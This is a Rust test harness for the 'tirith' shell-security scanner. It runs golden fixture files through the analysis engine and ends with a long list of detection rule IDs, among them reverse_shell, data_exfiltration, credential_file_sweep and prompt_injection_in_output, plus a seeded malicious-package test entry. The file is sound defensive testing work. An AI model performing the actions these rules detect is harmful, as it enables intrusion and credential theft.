use serde::Deserialize;
use std::collections::HashSet;
use std::fs;
use std::path::PathBuf;

use tirith_core::engine::{self, AnalysisContext};
use tirith_core::extract::ScanContext;
use tirith_core::tokenize::ShellType;
use tirith_core::verdict::Action;

fn isolate_fixture_state() -> tirith_test_support::GlobalStateGuard {
    let mut global =
        tirith_test_support::GlobalStateGuard::new().expect("isolate golden-fixture process state");
    // Every test in this binary enters here with both DB paths redirected to
    // fresh, empty locations. Refresh only here, never after restoring the
    // operator's paths: a newer signed DB would raise the process-wide
    // generation floor even after the next guard hides its files.
    tirith_core::threatdb::ThreatDb::refresh_cache();
    tirith_core::context_detect::invalidate_cache();
    global.after_restore(tirith_core::context_detect::invalidate_cache);
    global
}

#[derive(Debug, Deserialize)]
struct FixtureFile {
    fixture: Vec<Fixture>,
}

#[derive(Debug, Deserialize)]
#[allow(dead_code)]
struct Fixture {
    name: String,
    min_milestone: u8,
    input: String,
    context: String,
    #[serde(default = "default_shell")]
    shell: String,
    expected_action: String,
    expected_rules: Vec<String>,
    /// Require exact equality of the unique RuleId projection, rather than the
    /// legacy subset assertion used by older broad fixtures.
    #[serde(default)]
    exact_rules: bool,
    /// Rule IDs that MUST NOT appear — pins double-fire boundaries the
    /// positive-only `expected_rules` list would silently accept.
    #[serde(default)]
    forbidden_rules: Vec<String>,
    #[serde(default)]
    raw_bytes: Vec<u8>,
    /// Build a real PDF containing this text and use its bytes as the FileScan
    /// input. Keeps PDF fixtures readable while exercising byte dispatch and the
    /// real lopdf extraction seam.
    #[serde(default)]
    pdf_text: Option<String>,
    #[serde(default)]
    pdf_fragments: Vec<String>,
    #[serde(default)]
    pdf_tj_fragments: Vec<String>,
    #[serde(default)]
    pdf_encoded_text: Option<String>,
    #[serde(default)]
    pdf_unsupported_encoding: bool,
    #[serde(default)]
    pdf_actual_text: Option<String>,
    #[serde(default)]
    pdf_type3_d0: bool,
    #[serde(default)]
    pdf_embedded_empty_glyph: bool,
    #[serde(default)]
    pdf_hidden: bool,
    /// File path for file-scan context fixtures.
    #[serde(default)]
    file_path: Option<String>,
    /// `false` reads the input the way an interactive shell that does not
    /// treat a word-start `#` as a comment runs it (`--no-interactive-comments`
    /// from the bash/zsh hooks).
    #[serde(default = "default_interactive_comments")]
    interactive_comments: bool,
}

fn default_shell() -> String {
    "posix".to_string()
}

fn default_interactive_comments() -> bool {
    true
}

#[allow(clippy::too_many_arguments)]
fn build_pdf_fixture(
    text_fragments: &[String],
    tj_fragments: &[String],
    encoded_text: Option<&str>,
    actual_text: Option<&str>,
    hidden: bool,
    unsupported_encoding: bool,
    type3_d0: bool,
    embedded_empty_glyph: bool,
) -> Vec<u8> {
    use lopdf::content::{Content, Operation};
    use lopdf::{Dictionary, Document, Object, Stream};

    let mut operations = if let Some(actual_text) = actual_text {
        let mut property = Dictionary::new();
        property.set("ActualText", Object::string_literal(actual_text));
        vec![
            Operation::new(
                "BDC",
                vec![Object::Name(b"Span".to_vec()), Object::Dictionary(property)],
            ),
            Operation::new("EMC", vec![]),
        ]
    } else {
        vec![
            Operation::new("BT", vec![]),
            Operation::new("Tf", vec!["F1".into(), if hidden { 0 } else { 12 }.into()]),
        ]
    };
    let mut cmap_entries = Vec::new();
    if actual_text.is_some() {
        // ActualText is an extraction replacement and is not itself painted.
    } else if let Some(encoded_text) = encoded_text {
        let mut shown = Vec::new();
        for (index, character) in encoded_text.encode_utf16().enumerate() {
            let code = u16::try_from(index + 1).expect("fixture text is bounded");
            shown.extend_from_slice(&code.to_be_bytes());
            cmap_entries.push((code, character));
        }
        operations.push(Operation::new(
            "Tj",
            vec![Object::String(shown, lopdf::StringFormat::Hexadecimal)],
        ));
    } else if !tj_fragments.is_empty() {
        let mut items = Vec::new();
        for (index, text) in tj_fragments.iter().enumerate() {
            if index > 0 {
                items.push((-500).into());
            }
            items.push(Object::string_literal(text.as_str()));
        }
        operations.push(Operation::new("TJ", vec![Object::Array(items)]));
    } else {
        operations.extend(
            text_fragments
                .iter()
                .map(|text| Operation::new("Tj", vec![Object::string_literal(text.as_str())])),
        );
    }
    if actual_text.is_none() {
        operations.push(Operation::new("ET", vec![]));
    }
    let content = Content { operations }.encode().expect("encode fixture PDF");
    let mut doc = Document::with_version("1.5");
    let pages_id = doc.new_object_id();
    let mut font = Dictionary::new();
    font.set("Type", "Font");
    font.set(
        "Subtype",
        if type3_d0 {
            "Type3"
        } else if encoded_text.is_some() || unsupported_encoding {
            "Type0"
        } else {
            "Type1"
        },
    );
    font.set("BaseFont", "Helvetica");
    if type3_d0 {
        let mut char_procs = Dictionary::new();
        let char_proc_id = doc.add_object(Stream::new(Dictionary::new(), b"600 0 d0".to_vec()));
        char_procs.set("A", char_proc_id);
        let mut encoding = Dictionary::new();
        encoding.set(
            "Differences",
            vec![Object::Integer(65), Object::Name(b"A".to_vec())],
        );
        font.set("FontBBox", vec![0.into(), 0.into(), 0.into(), 0.into()]);
        font.set(
            "FontMatrix",
            vec![
                Object::Real(0.001),
                0.into(),
                0.into(),
                Object::Real(0.001),
                0.into(),
                0.into(),
            ],
        );
        font.set("CharProcs", char_procs);
        font.set("Encoding", encoding);
        font.set("FirstChar", 65);
        font.set("LastChar", 65);
        font.set("Widths", vec![Object::Integer(600)]);
    } else if encoded_text.is_some() || unsupported_encoding {
        let mut cid_system_info = Dictionary::new();
        cid_system_info.set("Registry", Object::string_literal("Adobe"));
        cid_system_info.set("Ordering", Object::string_literal("Identity"));
        cid_system_info.set("Supplement", 0);
        let mut descendant = Dictionary::new();
        descendant.set("Type", "Font");
        descendant.set("Subtype", "CIDFontType2");
        descendant.set("BaseFont", "Helvetica");
        descendant.set("CIDSystemInfo", cid_system_info);
        descendant.set("DW", 600);
        let descendant_id = doc.add_object(descendant);
        font.set("DescendantFonts", vec![Object::Reference(descendant_id)]);
        font.set(
            "Encoding",
            if unsupported_encoding {
                "Unsupported-CMap"
            } else {
                "Identity-H"
            },
        );
    } else {
        font.set("FirstChar", 0);
        font.set("LastChar", 255);
        font.set(
            "Widths",
            (0..=255).map(|_| Object::Integer(600)).collect::<Vec<_>>(),
        );
    }
    if encoded_text.is_some() && !unsupported_encoding {
        let mut cmap = String::from(
            "/CIDInit /ProcSet findresource begin\n12 dict begin\nbegincmap\n/CMapType 2 def\n",
        );
        cmap.push_str(&format!("{} beginbfchar\n", cmap_entries.len()));
        for (code, character) in &cmap_entries {
            cmap.push_str(&format!("<{code:04X}> <{character:04X}>\n"));
        }
        cmap.push_str("endbfchar\nendcmap\nend\nend\n");
        let cmap_id = doc.add_object(Stream::new(Dictionary::new(), cmap.into_bytes()));
        font.set("ToUnicode", cmap_id);
    }
    if embedded_empty_glyph {
        let font_file_id = doc.add_object(Stream::new(Dictionary::new(), Vec::new()));
        let mut descriptor = Dictionary::new();
        descriptor.set("Type", "FontDescriptor");
        descriptor.set("FontName", "Helvetica");
        descriptor.set("FontFile", font_file_id);
        font.set("FontDescriptor", doc.add_object(descriptor));
    }
    let font_id = doc.add_object(font);
    let mut fonts = Dictionary::new();
    fonts.set("F1", font_id);
    let mut resources = Dictionary::new();
    resources.set("Font", fonts);
    let resources_id = doc.add_object(resources);
    let content_id = doc.add_object(Stream::new(Dictionary::new(), content));
    let mut page = Dictionary::new();
    page.set("Type", "Page");
    page.set("Parent", pages_id);
    page.set("Contents", content_id);
    let page_id = doc.add_object(page);
    let mut pages = Dictionary::new();
    pages.set("Type", "Pages");
    pages.set("Kids", vec![Object::Reference(page_id)]);
    pages.set("Count", 1);
    pages.set("Resources", resources_id);
    pages.set("MediaBox", vec![0.into(), 0.into(), 595.into(), 842.into()]);
    doc.objects.insert(pages_id, Object::Dictionary(pages));
    let mut catalog = Dictionary::new();
    catalog.set("Type", "Catalog");
    catalog.set("Pages", pages_id);
    let catalog_id = doc.add_object(catalog);
    doc.trailer.set("Root", catalog_id);
    let mut bytes = Vec::new();
    doc.save_to(&mut bytes).expect("save fixture PDF");
    bytes
}

fn fixture_raw_bytes(fixture: &Fixture, context: ScanContext) -> Option<Vec<u8>> {
    if !fixture.pdf_fragments.is_empty() || !fixture.pdf_tj_fragments.is_empty() {
        Some(build_pdf_fixture(
            &fixture.pdf_fragments,
            &fixture.pdf_tj_fragments,
            fixture.pdf_encoded_text.as_deref(),
            fixture.pdf_actual_text.as_deref(),
            fixture.pdf_hidden,
            fixture.pdf_unsupported_encoding,
            fixture.pdf_type3_d0,
            fixture.pdf_embedded_empty_glyph,
        ))
    } else if let Some(text) = fixture.pdf_text.as_ref() {
        Some(build_pdf_fixture(
            std::slice::from_ref(text),
            &[],
            fixture.pdf_encoded_text.as_deref(),
            fixture.pdf_actual_text.as_deref(),
            fixture.pdf_hidden,
            fixture.pdf_unsupported_encoding,
            fixture.pdf_type3_d0,
            fixture.pdf_embedded_empty_glyph,
        ))
    } else if fixture.pdf_encoded_text.is_some()
        || fixture.pdf_unsupported_encoding
        || fixture.pdf_actual_text.is_some()
        || fixture.pdf_type3_d0
        || fixture.pdf_embedded_empty_glyph
    {
        Some(build_pdf_fixture(
            &[],
            &[],
            fixture.pdf_encoded_text.as_deref(),
            fixture.pdf_actual_text.as_deref(),
            fixture.pdf_hidden,
            fixture.pdf_unsupported_encoding,
            fixture.pdf_type3_d0,
            fixture.pdf_embedded_empty_glyph,
        ))
    } else if !fixture.raw_bytes.is_empty() {
        Some(fixture.raw_bytes.clone())
    } else if matches!(context, ScanContext::Paste | ScanContext::FileScan) {
        Some(fixture.input.as_bytes().to_vec())
    } else {
        None
    }
}

fn fixtures_dir() -> PathBuf {
    PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .parent()
        .unwrap()
        .parent()
        .unwrap()
        .join("tests")
        .join("fixtures")
}

fn load_fixtures(filename: &str) -> Vec<Fixture> {
    let path = fixtures_dir().join(filename);
    let content = fs::read_to_string(&path)
        .unwrap_or_else(|e| panic!("Failed to read {}: {}", path.display(), e));
    let file: FixtureFile = toml::from_str(&content)
        .unwrap_or_else(|e| panic!("Failed to parse {}: {}", path.display(), e));
    file.fixture
}

fn run_fixture(fixture: &Fixture) {
    let shell = fixture
        .shell
        .parse::<ShellType>()
        .unwrap_or(ShellType::Posix);

    let scan_context = match fixture.context.as_str() {
        "exec" => ScanContext::Exec,
        "paste" => ScanContext::Paste,
        "file" => ScanContext::FileScan,
        _ => panic!("Unknown context: {}", fixture.context),
    };

    let raw_bytes = fixture_raw_bytes(fixture, scan_context);

    let file_path = fixture.file_path.as_ref().map(std::path::PathBuf::from);

    let ctx = AnalysisContext {
        input: fixture.input.clone(),
        shell,
        scan_context,
        raw_bytes,
        interactive: true,
        cwd: None,
        file_path,
        repo_root: None,
        is_config_override: false,
        clipboard_html: None,
        card_ref: None,
        clipboard_source: tirith_core::clipboard::ClipboardSourceState::AbsentOrInvalid,
        python_inspect_inherited: false,
        cdpath_inherited: false,
        interactive_comments: fixture.interactive_comments,
    };

    let verdict = engine::analyze(&ctx);

    let expected_action = match fixture.expected_action.as_str() {
        "allow" => Action::Allow,
        "warn" => Action::Warn,
        "block" => Action::Block,
        other => panic!(
            "Unknown expected_action: {} in fixture {}",
            other, fixture.name
        ),
    };

    assert_eq!(
        verdict.action,
        expected_action,
        "Fixture '{}': expected {:?} but got {:?}. Findings: {:?}",
        fixture.name,
        expected_action,
        verdict.action,
        verdict
            .findings
            .iter()
            .map(|f| format!("{}: {}", f.rule_id, f.title))
            .collect::<Vec<_>>()
    );

    // Built once for both positive and negative assertions (a fixture may
    // declare only `forbidden_rules`).
    let found_rules: Vec<String> = verdict
        .findings
        .iter()
        .map(|f| f.rule_id.to_string())
        .collect();

    if fixture.exact_rules {
        let mut actual = found_rules.clone();
        actual.sort();
        actual.dedup();
        let mut expected = fixture.expected_rules.clone();
        expected.sort();
        expected.dedup();
        assert_eq!(
            actual, expected,
            "Fixture '{}': exact RuleId projection differs",
            fixture.name
        );
    } else {
        for expected_rule in &fixture.expected_rules {
            assert!(
                found_rules.contains(expected_rule),
                "Fixture '{}': expected rule '{}' not found. Found rules: {:?}",
                fixture.name,
                expected_rule,
                found_rules
            );
        }
    }

    for forbidden in &fixture.forbidden_rules {
        assert!(
            !found_rules.contains(forbidden),
            "Fixture '{}': forbidden rule '{}' was found in verdict. Findings: {:?}",
            fixture.name,
            forbidden,
            found_rules
        );
    }
}

#[test]
fn test_hostname_fixtures() {
    let _global = isolate_fixture_state();
    let fixtures = load_fixtures("hostname.toml");
    let count = fixtures.len();
    for fixture in &fixtures {
        run_fixture(fixture);
    }
    eprintln!("Passed {count} hostname fixtures");
}

#[test]
fn test_path_fixtures() {
    let _global = isolate_fixture_state();
    let fixtures = load_fixtures("path.toml");
    let count = fixtures.len();
    for fixture in &fixtures {
        run_fixture(fixture);
    }
    eprintln!("Passed {count} path fixtures");
}

#[test]
fn test_transport_fixtures() {
    let _global = isolate_fixture_state();
    let fixtures = load_fixtures("transport.toml");
    let count = fixtures.len();
    for fixture in &fixtures {
        run_fixture(fixture);
    }
    eprintln!("Passed {count} transport fixtures");
}

#[test]
fn test_terminal_fixtures() {
    let _global = isolate_fixture_state();
    let fixtures = load_fixtures("terminal.toml");
    let count = fixtures.len();
    for fixture in &fixtures {
        run_fixture(fixture);
    }
    eprintln!("Passed {count} terminal fixtures");
}

#[test]
fn test_command_fixtures() {
    let _global = isolate_fixture_state();
    let fixtures = load_fixtures("command.toml");
    let count = fixtures.len();
    for fixture in &fixtures {
        run_fixture(fixture);
    }
    eprintln!("Passed {count} command fixtures");
}

#[test]
fn test_ecosystem_fixtures() {
    let _global = isolate_fixture_state();
    let fixtures = load_fixtures("ecosystem.toml");
    let count = fixtures.len();
    for fixture in &fixtures {
        run_fixture(fixture);
    }
    eprintln!("Passed {count} ecosystem fixtures");
}

#[test]
fn test_environment_fixtures() {
    let _global = isolate_fixture_state();
    let fixtures = load_fixtures("environment.toml");
    let count = fixtures.len();
    for fixture in &fixtures {
        run_fixture(fixture);
    }
    eprintln!("Passed {count} environment fixtures");
}

#[test]
fn test_clean_fixtures() {
    let _global = isolate_fixture_state();
    let fixtures = load_fixtures("clean.toml");
    let count = fixtures.len();
    for fixture in &fixtures {
        run_fixture(fixture);
    }
    eprintln!("Passed {count} clean fixtures");
}

#[test]
fn test_shell_weirdness_fixtures() {
    let _global = isolate_fixture_state();
    let fixtures = load_fixtures("shell_weirdness.toml");
    let count = fixtures.len();
    for fixture in &fixtures {
        run_fixture(fixture);
    }
    eprintln!("Passed {count} shell weirdness fixtures");
}

#[test]
fn test_configfile_fixtures() {
    let _global = isolate_fixture_state();
    let fixtures = load_fixtures("configfile.toml");
    let count = fixtures.len();
    for fixture in &fixtures {
        run_fixture(fixture);
    }
    eprintln!("Passed {count} configfile fixtures");
}

#[test]
fn test_policy_fixtures() {
    let _global = isolate_fixture_state();
    let fixtures = load_fixtures("policy.toml");
    let count = fixtures.len();
    for fixture in &fixtures {
        run_fixture(fixture);
    }
    eprintln!("Passed {count} policy fixtures");
}

/// Documented-behavior regression guard: every `documented_commands.toml`
/// fixture encodes a contract promised in the README/TIRITH.md.
#[test]
fn test_documented_commands_fixtures() {
    let _global = isolate_fixture_state();
    let fixtures = load_fixtures("documented_commands.toml");
    let count = fixtures.len();
    assert!(
        count > 0,
        "documented_commands.toml is the project's doc-contract guard — must never be empty"
    );
    for fixture in &fixtures {
        run_fixture(fixture);
    }
    eprintln!("Passed {count} documented-command fixtures");
}

#[test]
fn test_rendered_fixtures() {
    let _global = isolate_fixture_state();
    let fixtures = load_fixtures("rendered.toml");
    let count = fixtures.len();
    for fixture in &fixtures {
        run_fixture(fixture);
    }
    eprintln!("Passed {count} rendered fixtures");
}

#[test]
fn test_credential_fixtures() {
    let _global = isolate_fixture_state();
    let fixtures = load_fixtures("credential.toml");
    let count = fixtures.len();
    for fixture in &fixtures {
        run_fixture(fixture);
    }
    eprintln!("Passed {count} credential fixtures");
}

/// C05 Web3 source-to-sink contracts. Kept in a dedicated file so later Web3
/// parser and policy slices can extend the corpus without hiding the DLP
/// source-only/sink-only boundary among the legacy command fixtures.
#[test]
fn test_web3_fixtures() {
    let _global = isolate_fixture_state();
    let fixtures = load_fixtures("web3.toml");
    let count = fixtures.len();
    assert!(count > 0, "web3.toml must contain C05 boundary fixtures");
    for fixture in &fixtures {
        run_fixture(fixture);
    }
    eprintln!("Passed {count} Web3 fixtures");
}

#[test]
fn test_codefile_fixtures() {
    let _global = isolate_fixture_state();
    let fixtures = load_fixtures("codefile.toml");
    let count = fixtures.len();
    for fixture in &fixtures {
        run_fixture(fixture);
    }
    eprintln!("Passed {count} codefile fixtures");
}

#[test]
fn test_cifile_fixtures() {
    let _global = isolate_fixture_state();
    let fixtures = load_fixtures("cifile.toml");
    let count = fixtures.len();
    for fixture in &fixtures {
        run_fixture(fixture);
    }
    eprintln!("Passed {count} cifile fixtures");
}

#[test]
fn test_aifile_fixtures() {
    let _global = isolate_fixture_state();
    let fixtures = load_fixtures("aifile.toml");
    let count = fixtures.len();
    for fixture in &fixtures {
        run_fixture(fixture);
    }
    eprintln!("Passed {count} aifile fixtures");
}

#[test]
fn test_threatintel_fixtures() {
    let global = isolate_fixture_state();
    use ed25519_dalek::SigningKey;
    use tirith_core::threatdb::{Confidence, Ecosystem, ThreatDbWriter, ThreatSource};

    // Install only the committed primary so a preferred v2 sibling in the
    // checkout cannot shadow it during path resolution.
    let test_db_path = fixtures_dir().join("test-threatdb.dat");
    fs::copy(&test_db_path, &global.roots().threatdb).unwrap_or_else(|error| {
        panic!(
            "Failed to install test threat DB from {}: {error}. Run: cargo test -p tirith-core --test generate_test_fixtures -- --ignored",
            test_db_path.display()
        )
    });

    // The committed primary fixture's signing key is intentionally unavailable.
    // Add the Maven regression record through the supported unsigned local
    // supplemental layer instead of rotating the embedded production trust key.
    let mut seed = ed25519_dalek::SecretKey::default();
    getrandom::fill(&mut seed).expect("obtain OS randomness for the fixture signing key");
    let signing_key = SigningKey::from_bytes(&seed);
    let mut supplemental = ThreatDbWriter::new(1_700_000_001, 1);
    supplemental.add_package(
        Ecosystem::Maven,
        "com.evil:malicious-plugin",
        &["1.0"],
        ThreatSource::OssfMalicious,
        Confidence::Confirmed,
        false,
        Some("https://example.com/advisory/malicious-maven-plugin"),
    );
    supplemental
        .write_to(&global.roots().threatdb_supplemental, &signing_key)
        .expect("write Maven supplemental fixture");

    tirith_core::threatdb::ThreatDb::refresh_cache();

    let fixtures = load_fixtures("threatintel.toml");
    let count = fixtures.len();
    for fixture in &fixtures {
        run_fixture(fixture);
    }
    eprintln!("Passed {count} threatintel fixtures");
}

#[test]
fn test_fixture_count() {
    let _global = isolate_fixture_state();
    let files = [
        "hostname.toml",
        "path.toml",
        "transport.toml",
        "terminal.toml",
        "command.toml",
        "ecosystem.toml",
        "environment.toml",
        "clean.toml",
        "shell_weirdness.toml",
        "policy.toml",
        "configfile.toml",
        "rendered.toml",
        "credential.toml",
        "web3.toml",
        "codefile.toml",
        "threatintel.toml",
    ];

    let total: usize = files.iter().map(|f| load_fixtures(f).len()).sum();
    eprintln!("Total golden fixtures: {total}");
    assert!(
        total >= 200,
        "Expected at least 200 golden fixtures, found {total}"
    );
}

fn public_sensitive_asset_gate(input: &str) -> bool {
    use tirith_core::sensitive_assets::{DetectionContext, SensitiveAssetRegistry};

    // Mirror the public portion of the engine's central C04 registry gate. The
    // registry owns symbolic secret references and structured secret values;
    // reviewed path candidates are confirmed word-by-word so an unrelated path
    // elsewhere in prose does not become a fabricated source-to-sink proof.
    if !SensitiveAssetRegistry::observe(input, DetectionContext::Exec).is_empty() {
        return true;
    }
    for shell in [
        ShellType::Posix,
        ShellType::Fish,
        ShellType::PowerShell,
        ShellType::Cmd,
    ] {
        for segment in tirith_core::tokenize::tokenize(input, shell) {
            for word in segment.args {
                if SensitiveAssetRegistry::classify_path(&word).is_some() {
                    return true;
                }
            }
        }
    }
    false
}

/// Verify the combined production Tier-1 gates catch every rule-triggering
/// fixture. C04 registry-owned wallet paths and symbolic environment references
/// are deliberately not duplicated in PATTERN_TABLE.
#[test]
fn test_tier1_coverage() {
    let _global = isolate_fixture_state();
    let files = [
        "hostname.toml",
        "path.toml",
        "transport.toml",
        "terminal.toml",
        "command.toml",
        "ecosystem.toml",
        "credential.toml",
        "web3.toml",
    ];

    let mut missed = Vec::new();

    for filename in &files {
        let fixtures = load_fixtures(filename);
        for fixture in &fixtures {
            if fixture.expected_action == "allow" && fixture.expected_rules.is_empty() {
                continue;
            }
            let scan_context = match fixture.context.as_str() {
                "exec" => ScanContext::Exec,
                "paste" => ScanContext::Paste,
                _ => continue,
            };
            let shell = fixture
                .shell
                .parse::<ShellType>()
                .unwrap_or(ShellType::Posix);

            // Paste: byte scan catches bidi/zero-width/etc., bypassing the tier-1 regex.
            if scan_context == ScanContext::Paste {
                let bytes = if !fixture.raw_bytes.is_empty() {
                    &fixture.raw_bytes
                } else {
                    fixture.input.as_bytes()
                };
                let byte_scan = tirith_core::extract::scan_bytes(bytes);
                let byte_triggered = byte_scan.has_ansi_escapes
                    || byte_scan.has_control_chars
                    || byte_scan.has_bidi_controls
                    || byte_scan.has_zero_width
                    || byte_scan.has_invalid_utf8
                    || byte_scan.has_unicode_tags
                    || byte_scan.has_variation_selectors
                    || byte_scan.has_invisible_math_operators
                    || byte_scan.has_invisible_whitespace
                    || byte_scan.has_hangul_fillers
                    || byte_scan.has_confusable_text;

                if byte_triggered {
                    continue;
                }
            }

            // Exec: byte scan bypasses tier-1 via the exec_bidi_triggered path in engine.rs.
            if scan_context == ScanContext::Exec {
                let byte_scan = tirith_core::extract::scan_bytes(fixture.input.as_bytes());
                if byte_scan.has_ansi_escapes
                    || byte_scan.has_control_chars
                    || byte_scan.has_bidi_controls
                    || byte_scan.has_zero_width
                    || byte_scan.has_unicode_tags
                    || byte_scan.has_variation_selectors
                    || byte_scan.has_invisible_math_operators
                    || byte_scan.has_invisible_whitespace
                    || byte_scan.has_hangul_fillers
                    || byte_scan.has_confusable_text
                {
                    continue;
                }
            }

            let regex_triggered =
                tirith_core::extract::tier1_scan_for_shell(&fixture.input, scan_context, shell);
            let sensitive_asset_triggered = public_sensitive_asset_gate(&fixture.input);
            // The Exec gate's executable-body trigger: a nested body (here an
            // `eval` of a trusted emitter whose output the same input can
            // steer) that Tirith cannot resolve never takes the fast exit.
            let body_triggered = scan_context == ScanContext::Exec
                && tirith_core::engine::exec_executable_body_triggered(&fixture.input, shell);
            // Fixtures are analyzed as interactive input (`run_fixture`), where
            // a history reference that rewrites the line is a trigger of its own.
            let history_triggered = tirith_core::engine::history_expansion_triggered(
                &fixture.input,
                shell,
                scan_context,
                true,
            );
            // So is a word-start `#` read by a shell without comment
            // recognition, for a fixture analyzed that way.
            let comments_triggered = tirith_core::engine::interactive_comments_triggered(
                &fixture.input,
                shell,
                scan_context,
                true,
                fixture.interactive_comments,
            );

            if !regex_triggered
                && !sensitive_asset_triggered
                && !body_triggered
                && !history_triggered
                && !comments_triggered
            {
                missed.push(format!(
                    "{}:{} (expected {})",
                    filename, fixture.name, fixture.expected_action
                ));
            }
        }
    }

    if !missed.is_empty() {
        panic!(
            "Tier 1 regex missed {} fixtures (security bug!):\n  {}",
            missed.len(),
            missed.join("\n  ")
        );
    }
}

const ALL_FIXTURE_FILES: &[&str] = &[
    "hostname.toml",
    "path.toml",
    "transport.toml",
    "terminal.toml",
    "command.toml",
    "ecosystem.toml",
    "environment.toml",
    "clean.toml",
    "shell_weirdness.toml",
    "policy.toml",
    "configfile.toml",
    "rendered.toml",
    "credential.toml",
    "web3.toml",
    "codefile.toml",
    "cifile.toml",
    "aifile.toml",
    "threatintel.toml",
    "injection_evasion.toml",
];

/// Output-direction fixtures — NOT in `ALL_FIXTURE_FILES` (those drive
/// `engine::analyze`; output fixtures need `engine::analyze_output`).
const OUTPUT_FIXTURE_FILES: &[&str] = &["output.toml"];

/// Spellings of commands that must get the same verdict: one
/// `[action, shell, command]` per line. They run through the whole engine, so
/// a form the tier-1 gate does not let through fails here too.
#[test]
fn test_command_forms() {
    let _state = isolate_fixture_state();
    let path = fixtures_dir().join("command_forms.jsonl");
    let forms = fs::read_to_string(&path).expect("read command_forms.jsonl");
    let mut wrong = Vec::new();
    for line in forms.lines() {
        let (expected, shell, input): (String, String, String) =
            serde_json::from_str(line).expect("[action, shell, command]");
        let verdict = engine::analyze(&AnalysisContext {
            input: input.clone(),
            shell: shell.parse().expect("shell name"),
            scan_context: ScanContext::Exec,
            raw_bytes: None,
            interactive: true,
            cwd: None,
            file_path: None,
            repo_root: None,
            is_config_override: false,
            clipboard_html: None,
            card_ref: None,
            clipboard_source: tirith_core::clipboard::ClipboardSourceState::AbsentOrInvalid,
            python_inspect_inherited: false,
            cdpath_inherited: false,
            interactive_comments: true,
        });
        let action = match verdict.action {
            Action::Allow => "allow",
            Action::Block => "block",
            _ => "warn",
        };
        if action != expected {
            let rules: Vec<String> = verdict
                .findings
                .iter()
                .map(|finding| finding.rule_id.to_string())
                .collect();
            wrong.push(format!(
                "{shell} {input:?}: {action} {rules:?}, not {expected}"
            ));
        }
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// Every RuleId variant (snake_case). Add new variants here; the test fails otherwise.
const ALL_RULE_IDS: &[&str] = &[
    // Hostname
    "non_ascii_hostname",
    "punycode_domain",
    "mixed_script_in_label",
    "userinfo_trick",
    "confusable_domain",
    "raw_ip_url",
    "non_standard_port",
    "invalid_host_chars",
    "trailing_dot_whitespace",
    "lookalike_tld",
    // Path
    "non_ascii_path",
    "homoglyph_in_path",
    "double_encoding",
    // Transport
    "plain_http_to_sink",
    "schemeless_to_sink",
    "insecure_tls_flags",
    "shortened_url",
    // Terminal deception
    "ansi_escapes",
    "control_chars",
    "bidi_controls",
    "zero_width_chars",
    "hidden_multiline",
    "unicode_tags",
    "invisible_math_operator",
    "variation_selector",
    "invisible_whitespace",
    "hangul_filler",
    "confusable_text",
    // Command shape
    "pipe_to_interpreter",
    "curl_pipe_shell",
    "wget_pipe_shell",
    "httpie_pipe_shell",
    "xh_pipe_shell",
    "dotfile_overwrite",
    "archive_extract",
    "proc_mem_access",
    "docker_remote_priv_esc",
    "credential_file_sweep",
    "base64_decode_execute",
    "data_exfiltration",
    "wrapper_chain_too_deep",
    "ps_set_execution_policy_bypass",
    "ps_defender_exclusion",
    "ps_inline_download_execute",
    // PR3 — LOTL command rules
    "reverse_shell",
    "interpreter_suspicious_inline_exec",
    // Code file scan
    "dynamic_code_execution",
    "obfuscated_payload",
    "suspicious_code_exfiltration",
    // Environment
    "proxy_env_set",
    "sensitive_env_export",
    "code_injection_env",
    "interpreter_hijack_env",
    "shell_injection_env",
    // Network destination
    "metadata_endpoint",
    "private_network_access",
    "command_network_deny",
    // Config file
    "config_injection",
    "config_suspicious_indicator",
    "config_malformed",
    "config_non_ascii",
    "config_invisible_unicode",
    "mcp_insecure_server",
    "mcp_untrusted_server",
    "mcp_duplicate_server_name",
    "mcp_overly_permissive",
    "mcp_suspicious_args",
    "mcp_server_drift",
    // Ecosystem
    "git_typosquat",
    "docker_untrusted_registry",
    "pip_url_install",
    "npm_url_install",
    "web3_rpc_endpoint",
    "web3_address_in_url",
    "vet_not_configured",
    // Install-command rules
    "repo_add_from_pipe",
    "unsigned_repo_trust",
    "gpg_check_disabled",
    "kubectl_apply_remote",
    "helm_untrusted_repo",
    "terraform_remote_module",
    "brew_untrusted_tap",
    // CI / repo supply-chain scan rules
    "workflow_unpinned_action",
    "workflow_dangerous_trigger",
    "workflow_curl_pipe_shell",
    "workflow_untrusted_input",
    "workflow_excessive_permissions",
    "workflow_run_trigger",
    "workflow_checkout_untrusted_ref",
    "workflow_cache_poisoning",
    "workflow_artifact_poisoning",
    "dockerfile_unpinned_image",
    "package_script_dangerous",
    // AI-relevant file hidden-content scan rules
    "notebook_hidden_content",
    "notebook_suspicious_output",
    "agent_instruction_hidden",
    "svg_script_embedded",
    "svg_external_reference",
    // Threat intelligence — local DB
    "threat_malicious_package",
    "threat_malicious_ip",
    "threat_package_typosquat",
    "threat_package_similar_name",
    "threat_unresolved_malicious_package",
    // Threat intelligence — supplemental feeds
    "threat_malicious_url",
    "threat_phishing_url",
    "threat_tor_exit_node",
    "threat_threat_fox_ioc",
    // Threat intelligence — real-time lookups
    "threat_osv_vulnerable",
    "threat_cisa_kev",
    "threat_suspicious_package",
    "threat_safe_browsing",
    "package_lookup_incomplete",
    // Agent skills
    "skill_install_blocked",
    "skill_unverified",
    "skill_known_malicious",
    "skill_hidden_code",
    "skill_bundled_modules",
    "skill_runs_on_install",
    // Package reputation rules (M6 ch6)
    "package_not_found_in_registry",
    "package_maintainer_change_recent",
    "package_ownership_transferred",
    "package_osv_advisory_active",
    "package_dependency_confusion",
    "package_install_script_network_call",
    "package_repo_mismatch",
    // Package-policy gated rules (M6 ch7)
    "package_policy_newer_than_days",
    "package_policy_low_downloads",
    "package_policy_typosquat_distance",
    "package_policy_unknown_package_with_install_scripts",
    "package_policy_not_found",
    // Rendered content
    "hidden_css_content",
    "hidden_color_content",
    "hidden_html_attribute",
    "markdown_comment",
    "html_comment",
    // Credential
    "credential_in_text",
    "high_entropy_secret",
    "private_key_exposed",
    // Cloaking
    "server_cloaking",
    // Clipboard
    "clipboard_hidden",
    // PDF
    "pdf_hidden_text",
    // Policy
    "policy_blocklisted",
    "agent_denied_by_policy",
    // Custom rules
    "custom_rule_match",
    // License/infrastructure
    "license_required",
    // Output-direction rules (M7 ch1)
    "output_osc52_clipboard_write",
    "output_hidden_text",
    "output_fake_prompt",
    "output_terminal_hyperlink_mismatch",
    "output_title_manipulation",
    "output_clear_screen",
    "output_truncated_escape_sequence",
    // Prompt-injection rules (M7 ch5)
    "prompt_injection_in_output",
